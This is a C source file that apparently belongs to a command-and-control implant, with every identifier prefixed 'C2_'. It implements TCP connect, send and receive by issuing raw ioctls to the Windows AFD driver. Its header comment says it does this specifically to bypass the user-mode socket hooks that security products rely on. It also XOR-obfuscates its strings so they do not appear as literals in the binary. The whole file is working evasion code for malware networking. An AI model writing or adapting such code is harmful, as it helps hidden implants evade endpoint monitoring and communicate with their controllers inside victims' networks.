/*
 * afd.c — TCP client sockets through \Device\Afd\Endpoint.
 *
 * Socket operations use NtDeviceIoControlFile against the AFD driver and
 * endpoint creation uses NtCreateFile, so the transport bypasses ws2_32 and
 * mswsock user-mode hooks. Callers pass resolved addresses; host name
 * resolution is the resolver module's concern.
 */

#define WIN32_LEAN_AND_MEAN

#include "afd.h"

#include "api.h"
#include "api_hash.h"
#include "ndll.h"
#include "obf.h"
#include "platform.h"

#include <stdatomic.h>
#include <stddef.h>
#include <stdint.h>
#include <string.h>

/* AFD wire values and status codes used by this client. */
#define C2_AFD_SOCKET_STREAM 1
#define C2_AFD_PROTO_TCP 6
#define C2_AFD_WILDCARD_SHARE 2
#define C2_AFD_TDI_RECEIVE_NORMAL 0x20u

#define C2_AFD_IOCTL_BIND 0x00012003u
#define C2_AFD_IOCTL_CONNECT 0x00012007u
#define C2_AFD_IOCTL_RECEIVE 0x00012017u
#define C2_AFD_IOCTL_SEND 0x0001201fu

/* Native create disposition/options; kept local so the AFD path does not
 * depend on Win32 header spellings. */
#define C2_AFD_FILE_OPEN_IF 3u

#define C2_AFD_STATUS_SUCCESS 0u
#define C2_AFD_STATUS_PENDING 0x00000103u
#define C2_AFD_STATUS_IO_TIMEOUT 0xc00000b5u
#define C2_AFD_STATUS_UNSUCCESSFUL 0xc0000001u
#define C2_AFD_STATUS_END_OF_FILE 0xc0000011u
#define C2_AFD_STATUS_PIPE_DISCONNECTED 0xc000014bu

#define C2_AFD_MAX_SOCKETS 32u
#define C2_AFD_MAX_ADDRS 8u

/* The path and extended-attribute name are decoded at use instead of sitting
 * in the image as literal strings. */
static const uint8_t afd_path_xor[] = {
    0x06, 0x5a, 0x1e, 0x5a, 0x3f, 0x5a, 0x2c, 0x5a, 0x33, 0x5a, 0x39,
    0x5a, 0x3f, 0x5a, 0x06, 0x5a, 0x1b, 0x5a, 0x3c, 0x5a, 0x3e, 0x5a,
    0x06, 0x5a, 0x1f, 0x5a, 0x34, 0x5a, 0x3e, 0x5a, 0x2a, 0x5a, 0x35,
    0x5a, 0x33, 0x5a, 0x34, 0x5a, 0x2e, 0x5a, 0x5a, 0x5a};

static const uint8_t afd_name_xor[] = {0x1b, 0x3c, 0x3e, 0x15, 0x2a, 0x3f,
                                       0x34, 0x0a, 0x3b, 0x39, 0x31, 0x3f,
                                       0x2e, 0x02, 0x02, 0x5a};

typedef struct {
  uint32_t next_entry_offset;
  uint8_t flags;
  uint8_t ea_name_length;
  uint16_t ea_value_length;
  char ea_name[16];
  struct {
    int32_t flags;
    uint32_t group_id;
    int32_t address_family;
    int32_t socket_type;
    int32_t protocol;
    uint32_t transport_device_name_length;
    WCHAR transport_device_name[1];
  } open_packet;
} c2_afd_open_ea;

_Static_assert(offsetof(c2_afd_open_ea, open_packet) == 24,
               "AFD EA header must end at offset 24");
_Static_assert(sizeof(c2_afd_open_ea) == 52, "AFD EA size mismatch");

typedef struct {
  uint32_t share_access;
  SOCKADDR address;
} c2_afd_bind_info;

_Static_assert(offsetof(c2_afd_bind_info, address) == 4,
               "AFD bind address offset mismatch");

typedef struct {
  uint8_t san_active;
  HANDLE root_endpoint;
  HANDLE connect_endpoint;
  SOCKADDR remote_address;
} c2_afd_connect_info;

_Static_assert(offsetof(c2_afd_connect_info, remote_address) ==
                   (sizeof(void *) == 8 ? 24u : 12u),
               "AFD connect address offset mismatch");

typedef struct {
  uint32_t length;
  char *buffer;
} c2_afd_wsabuf;

typedef struct {
  c2_afd_wsabuf *buffers;
  uint32_t buffer_count;
  uint32_t afd_flags;
  uint32_t tdi_flags;
} c2_afd_send_info;

typedef struct {
  c2_afd_wsabuf *buffers;
  uint32_t buffer_count;
  uint32_t afd_flags;
  uint32_t tdi_flags;
} c2_afd_recv_info;

typedef union {
  int32_t status;
  void *pointer;
} c2_afd_io_status_word;

typedef struct {
  c2_afd_io_status_word status;
  uintptr_t information;
} c2_afd_io_status_block;

typedef struct {
  HANDLE handle;
  HANDLE event;
  uint32_t timeout_ms;
  int used; /* 0 free, 1 reserved by connect, 2 active */
  atomic_flag io_lock;
} c2_afd_socket;

typedef struct {
  struct sockaddr_storage storage;
  int length;
} c2_afd_target;

static c2_afd_socket g_afd_sockets[C2_AFD_MAX_SOCKETS];
static atomic_flag g_afd_table_lock = ATOMIC_FLAG_INIT;

static void afd_table_lock(void) {
  while (atomic_flag_test_and_set_explicit(&g_afd_table_lock,
                                           memory_order_acquire))
    ;
}

static void afd_table_unlock(void) {
  atomic_flag_clear_explicit(&g_afd_table_lock, memory_order_release);
}

static void afd_slot_lock(c2_afd_socket *sock) {
  while (
      atomic_flag_test_and_set_explicit(&sock->io_lock, memory_order_acquire))
    ;
}

static void afd_slot_unlock(c2_afd_socket *sock) {
  atomic_flag_clear_explicit(&sock->io_lock, memory_order_release);
}

static int afd_reserve_slot(void) {
  afd_table_lock();
  for (unsigned i = 0; i < C2_AFD_MAX_SOCKETS; i++) {
    c2_afd_socket *sock = &g_afd_sockets[i];
    if (sock->used != 0)
      continue;
    afd_slot_lock(sock);
    sock->handle = NULL;
    sock->event = NULL;
    sock->timeout_ms = 0;
    sock->used = 1;
    afd_slot_unlock(sock);
    afd_table_unlock();
    return (int)i;
  }
  afd_table_unlock();
  return -1;
}

static void afd_release_reserved(int slot) {
  if (slot < 0 || (unsigned)slot >= C2_AFD_MAX_SOCKETS)
    return;
  afd_table_lock();
  c2_afd_socket *sock = &g_afd_sockets[slot];
  afd_slot_lock(sock);
  if (sock->used == 1) {
    sock->handle = NULL;
    sock->event = NULL;
    sock->timeout_ms = 0;
    sock->used = 0;
  }
  afd_slot_unlock(sock);
  afd_table_unlock();
}

static uint16_t afd_htons(uint16_t value) {
  return (uint16_t)((value >> 8) | (value << 8));
}

static int afd_parse_port(const char *port, uint16_t *out) {
  if (port == NULL || port[0] == '\0' || out == NULL)
    return -1;
  uint32_t value = 0;
  for (const char *p = port; *p != '\0'; p++) {
    if (*p < '0' || *p > '9')
      return -1;
    value = value * 10u + (uint32_t)(*p - '0');
    if (value > 65535u)
      return -1;
  }
  if (value == 0)
    return -1;
  *out = (uint16_t)value;
  return 0;
}

static int afd_open_socket(int family, HANDLE *out) {
  if (out == NULL)
    return -1;
  WCHAR path[32];
  char name[24];
  size_t path_bytes = c2_obf_decode(afd_path_xor, sizeof(afd_path_xor),
                                    (char *)path, sizeof(path));
  size_t name_len =
      c2_obf_decode(afd_name_xor, sizeof(afd_name_xor), name, sizeof(name));
  if (path_bytes < sizeof(WCHAR) || path_bytes % sizeof(WCHAR) != 0 ||
      name_len != 16)
    return -1;
  uint32_t path_chars = (uint32_t)(path_bytes / sizeof(WCHAR) - 1);

  c2_afd_open_ea ea;
  memset(&ea, 0, sizeof(ea));
  ea.ea_name_length = (uint8_t)(name_len - 1);
  ea.ea_value_length = (uint16_t)sizeof(ea.open_packet);
  memcpy(ea.ea_name, name, sizeof(ea.ea_name));
  ea.open_packet.flags = 0;
  ea.open_packet.group_id = 0;
  ea.open_packet.address_family = family;
  ea.open_packet.socket_type = C2_AFD_SOCKET_STREAM;
  ea.open_packet.protocol = C2_AFD_PROTO_TCP;
  ea.open_packet.transport_device_name_length = 0;

  /* Asynchronous open: NtDeviceIoControlFile returns STATUS_PENDING so the
   * event wait in afd_ioctl can enforce the socket's receive timeout. */
  return c2_win_nt_create_file_device(
      path, path_chars, GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
      FILE_SHARE_READ | FILE_SHARE_WRITE, C2_AFD_FILE_OPEN_IF, 0, &ea,
      (uint32_t)sizeof(ea), out);
}

static uint32_t afd_ioctl(c2_afd_socket *sock, uint32_t code, const void *in,
                          uint32_t in_len, void *out, uint32_t out_len,
                          uint32_t *bytes) {
  if (bytes != NULL)
    *bytes = 0;
  if (sock == NULL || sock->handle == NULL || sock->event == NULL)
    return C2_AFD_STATUS_UNSUCCESSFUL;
  if (!ResetEvent(sock->event))
    return C2_AFD_STATUS_UNSUCCESSFUL;

  c2_afd_io_status_block ios;
  memset(&ios, 0, sizeof(ios));
  uint32_t status =
      c2_win_nt_device_io_control(sock->handle, sock->event, &ios, code,
                                  (void *)(uintptr_t)in, in_len, out, out_len);
  if (status == C2_AFD_STATUS_PENDING) {
    DWORD wait = c2_win_wait_for_single_object(sock->event, sock->timeout_ms);
    if (wait == WAIT_TIMEOUT) {
      c2_afd_io_status_block cancel;
      memset(&cancel, 0, sizeof(cancel));
      (void)c2_win_nt_cancel_io_ex(sock->handle, &ios, &cancel);
      (void)c2_win_wait_for_single_object(sock->event, INFINITE);
      return C2_AFD_STATUS_IO_TIMEOUT;
    }
    if (wait != WAIT_OBJECT_0) {
      c2_afd_io_status_block cancel;
      memset(&cancel, 0, sizeof(cancel));
      (void)c2_win_nt_cancel_io_ex(sock->handle, &ios, &cancel);
      (void)c2_win_wait_for_single_object(sock->event, INFINITE);
      return C2_AFD_STATUS_UNSUCCESSFUL;
    }
    status = (uint32_t)ios.status.status;
  }
  if (status == C2_AFD_STATUS_SUCCESS && bytes != NULL)
    *bytes = (uint32_t)ios.information;
  return status;
}

static int afd_bind(c2_afd_socket *sock, const struct sockaddr *addr,
                    int addr_len) {
  if (addr == NULL || addr_len <= 0 ||
      addr_len > (int)sizeof(struct sockaddr_in6))
    return -1;
  uint8_t
      buffer[offsetof(c2_afd_bind_info, address) + sizeof(struct sockaddr_in6)];
  memset(buffer, 0, sizeof(buffer));
  uint32_t share = C2_AFD_WILDCARD_SHARE;
  memcpy(buffer, &share, sizeof(share));
  memcpy(buffer + offsetof(c2_afd_bind_info, address), addr, (size_t)addr_len);
  struct sockaddr_storage bound;
  memset(&bound, 0, sizeof(bound));
  uint32_t bytes = 0;
  uint32_t status =
      afd_ioctl(sock, C2_AFD_IOCTL_BIND, buffer,
                (uint32_t)(offsetof(c2_afd_bind_info, address) + addr_len),
                &bound, (uint32_t)sizeof(bound), &bytes);
  return status == C2_AFD_STATUS_SUCCESS ? 0 : -1;
}

static int afd_connect_addr(c2_afd_socket *sock, const struct sockaddr *addr,
                            int addr_len) {
  if (addr == NULL || addr_len <= 0 ||
      addr_len > (int)sizeof(struct sockaddr_in6))
    return -1;
  uint8_t buffer[offsetof(c2_afd_connect_info, remote_address) +
                 sizeof(struct sockaddr_in6)];
  memset(buffer, 0, sizeof(buffer));
  memcpy(buffer + offsetof(c2_afd_connect_info, remote_address), addr,
         (size_t)addr_len);
  uint32_t status = afd_ioctl(
      sock, C2_AFD_IOCTL_CONNECT, buffer,
      (uint32_t)(offsetof(c2_afd_connect_info, remote_address) + addr_len),
      NULL, 0, NULL);
  return status == C2_AFD_STATUS_SUCCESS ? 0 : -1;
}

static int afd_bind_wildcard(c2_afd_socket *sock, int family) {
  if (family == AF_INET) {
    struct sockaddr_in any;
    memset(&any, 0, sizeof(any));
    any.sin_family = AF_INET;
    any.sin_port = 0;
    any.sin_addr.s_addr = 0;
    return afd_bind(sock, (const struct sockaddr *)&any, (int)sizeof(any));
  }
  if (family == AF_INET6) {
    struct sockaddr_in6 any;
    memset(&any, 0, sizeof(any));
    any.sin6_family = AF_INET6;
    any.sin6_port = 0;
    return afd_bind(sock, (const struct sockaddr *)&any, (int)sizeof(any));
  }
  return -1;
}

static size_t afd_add_ipv4(c2_afd_target *out, size_t count, size_t max,
                           uint16_t port, const uint8_t addr[4]) {
  if (count >= max)
    return count;
  memset(&out[count], 0, sizeof(out[count]));
  struct sockaddr_in *sin = (struct sockaddr_in *)&out[count].storage;
  sin->sin_family = AF_INET;
  sin->sin_port = afd_htons(port);
  memcpy(&sin->sin_addr, addr, 4);
  out[count].length = (int)sizeof(*sin);
  return count + 1;
}

static size_t afd_add_ipv6(c2_afd_target *out, size_t count, size_t max,
                           uint16_t port, const uint8_t addr[16],
                           uint32_t scope_id) {
  if (count >= max)
    return count;
  memset(&out[count], 0, sizeof(out[count]));
  struct sockaddr_in6 *sin6 = (struct sockaddr_in6 *)&out[count].storage;
  sin6->sin6_family = AF_INET6;
  sin6->sin6_port = afd_htons(port);
  memcpy(&sin6->sin6_addr, addr, 16);
  sin6->sin6_scope_id = scope_id;
  out[count].length = (int)sizeof(*sin6);
  return count + 1;
}

static int afd_connect_targets(const c2_afd_target *targets,
                               size_t target_count, uint32_t timeout_ms) {
  if (targets == NULL || target_count == 0 || c2_win_api_init() != 0)
    return -1;
  if (timeout_ms == 0)
    timeout_ms = 30000u;
  else if (timeout_ms == INFINITE || timeout_ms > 0x7fffffffu)
    timeout_ms = 0x7fffffffu;
  int slot = afd_reserve_slot();
  if (slot < 0)
    return -1;
  for (size_t i = 0; i < target_count; i++) {
    int family = targets[i].storage.ss_family;
    HANDLE handle = NULL;
    if (afd_open_socket(family, &handle) != 0)
      continue;
    HANDLE event = CreateEventA(NULL, FALSE, FALSE, NULL);
    if (event == NULL) {
      CloseHandle(handle);
      continue;
    }
    c2_afd_socket sock;
    memset(&sock, 0, sizeof(sock));
    sock.handle = handle;
    sock.event = event;
    sock.timeout_ms = timeout_ms;
    sock.used = 0;
    if (afd_bind_wildcard(&sock, family) != 0 ||
        afd_connect_addr(&sock, (const struct sockaddr *)&targets[i].storage,
                         targets[i].length) != 0) {
      CloseHandle(event);
      CloseHandle(handle);
      continue;
    }
    c2_afd_socket *dst = &g_afd_sockets[slot];
    afd_table_lock();
    afd_slot_lock(dst);
    if (dst->used == 1) {
      dst->handle = sock.handle;
      dst->event = sock.event;
      dst->timeout_ms = sock.timeout_ms;
      dst->used = 2;
      afd_slot_unlock(dst);
      afd_table_unlock();
      return slot;
    }
    afd_slot_unlock(dst);
    afd_table_unlock();
    CloseHandle(event);
    CloseHandle(handle);
    afd_release_reserved(slot);
    return -1;
  }
  afd_release_reserved(slot);
  return -1;
}

int c2_win_afd_connect_addr(uint8_t family, const uint8_t *addr,
                            uint32_t scope_id, uint16_t port,
                            uint32_t timeout_ms) {
  if (addr == NULL || port == 0)
    return -1;
  c2_afd_target target;
  memset(&target, 0, sizeof(target));
  if (family == C2_HOST_FAMILY_V4) {
    struct sockaddr_in *sin = (struct sockaddr_in *)&target.storage;
    sin->sin_family = AF_INET;
    sin->sin_port = afd_htons(port);
    memcpy(&sin->sin_addr, addr, 4);
    target.length = (int)sizeof(*sin);
  } else if (family == C2_HOST_FAMILY_V6) {
    struct sockaddr_in6 *sin6 = (struct sockaddr_in6 *)&target.storage;
    sin6->sin6_family = AF_INET6;
    sin6->sin6_port = afd_htons(port);
    memcpy(&sin6->sin6_addr, addr, 16);
    sin6->sin6_scope_id = scope_id;
    target.length = (int)sizeof(*sin6);
  } else {
    return -1;
  }
  return afd_connect_targets(&target, 1, timeout_ms);
}

int c2_win_afd_connect(const char *host, const char *port,
                       uint32_t timeout_ms) {
  if (host == NULL || port == NULL || c2_win_api_init() != 0)
    return -1;
  uint16_t port_number = 0;
  if (afd_parse_port(port, &port_number) != 0)
    return -1;
  c2_host_addr addrs[C2_AFD_MAX_ADDRS];
  size_t count = 0;
  if (c2_platform_resolve_host(host, addrs, C2_AFD_MAX_ADDRS, &count) != 0)
    return -1;
  c2_afd_target targets[C2_AFD_MAX_ADDRS];
  size_t n = 0;
  for (size_t i = 0; i < count && n < C2_AFD_MAX_ADDRS; i++) {
    if (addrs[i].family == C2_HOST_FAMILY_V4)
      n = afd_add_ipv4(targets, n, C2_AFD_MAX_ADDRS, port_number,
                       addrs[i].addr);
    else if (addrs[i].family == C2_HOST_FAMILY_V6)
      n = afd_add_ipv6(targets, n, C2_AFD_MAX_ADDRS, port_number, addrs[i].addr,
                       addrs[i].scope_id);
  }
  return afd_connect_targets(targets, n, timeout_ms);
}

int c2_win_afd_send(int slot, const uint8_t *buf, size_t len) {
  if (slot < 0 || (unsigned)slot >= C2_AFD_MAX_SOCKETS || buf == NULL)
    return -1;
  c2_afd_socket *sock = &g_afd_sockets[slot];
  afd_slot_lock(sock);
  if (sock->used != 2 || sock->handle == NULL || sock->event == NULL) {
    afd_slot_unlock(sock);
    return -1;
  }
  if (len == 0) {
    afd_slot_unlock(sock);
    return 0;
  }
  uint32_t chunk = len > 0x7fffffffu ? 0x7fffffffu : (uint32_t)len;
  c2_afd_wsabuf wsabuf;
  wsabuf.length = chunk;
  wsabuf.buffer = (char *)(uintptr_t)buf;
  c2_afd_send_info info;
  memset(&info, 0, sizeof(info));
  info.buffers = &wsabuf;
  info.buffer_count = 1;
  uint32_t bytes = 0;
  uint32_t status = afd_ioctl(sock, C2_AFD_IOCTL_SEND, &info,
                              (uint32_t)sizeof(info), NULL, 0, &bytes);
  if (status != C2_AFD_STATUS_SUCCESS || bytes == 0) {
    afd_slot_unlock(sock);
    return -1;
  }
  if (bytes > chunk)
    bytes = chunk;
  afd_slot_unlock(sock);
  return (int)bytes;
}

int c2_win_afd_recv(int slot, uint8_t *buf, size_t cap) {
  if (slot < 0 || (unsigned)slot >= C2_AFD_MAX_SOCKETS || buf == NULL)
    return -1;
  c2_afd_socket *sock = &g_afd_sockets[slot];
  afd_slot_lock(sock);
  if (sock->used != 2 || sock->handle == NULL || sock->event == NULL) {
    afd_slot_unlock(sock);
    return -1;
  }
  if (cap == 0) {
    afd_slot_unlock(sock);
    return 0;
  }
  uint32_t chunk = cap > 0x7fffffffu ? 0x7fffffffu : (uint32_t)cap;
  c2_afd_wsabuf wsabuf;
  wsabuf.length = chunk;
  wsabuf.buffer = (char *)buf;
  c2_afd_recv_info info;
  memset(&info, 0, sizeof(info));
  info.buffers = &wsabuf;
  info.buffer_count = 1;
  info.tdi_flags = C2_AFD_TDI_RECEIVE_NORMAL;
  uint32_t bytes = 0;
  uint32_t status = afd_ioctl(sock, C2_AFD_IOCTL_RECEIVE, &info,
                              (uint32_t)sizeof(info), NULL, 0, &bytes);
  if (status == C2_AFD_STATUS_SUCCESS) {
    if (bytes == 0) {
      afd_slot_unlock(sock);
      return 0;
    }
    if (bytes > chunk)
      bytes = chunk;
    afd_slot_unlock(sock);
    return (int)bytes;
  }
  if (status == C2_AFD_STATUS_END_OF_FILE ||
      status == C2_AFD_STATUS_PIPE_DISCONNECTED) {
    afd_slot_unlock(sock);
    return 0;
  }
  afd_slot_unlock(sock);
  return -1;
}

void c2_win_afd_close(int slot) {
  if (slot < 0 || (unsigned)slot >= C2_AFD_MAX_SOCKETS)
    return;
  c2_afd_socket *sock = &g_afd_sockets[slot];
  afd_table_lock();
  afd_slot_lock(sock);
  if (sock->used == 0) {
    afd_slot_unlock(sock);
    afd_table_unlock();
    return;
  }
  HANDLE event = sock->event;
  HANDLE handle = sock->handle;
  sock->used = 0;
  sock->event = NULL;
  sock->handle = NULL;
  sock->timeout_ms = 0;
  afd_slot_unlock(sock);
  afd_table_unlock();
  if (event != NULL)
    CloseHandle(event);
  if (handle != NULL)
    CloseHandle(handle);
}
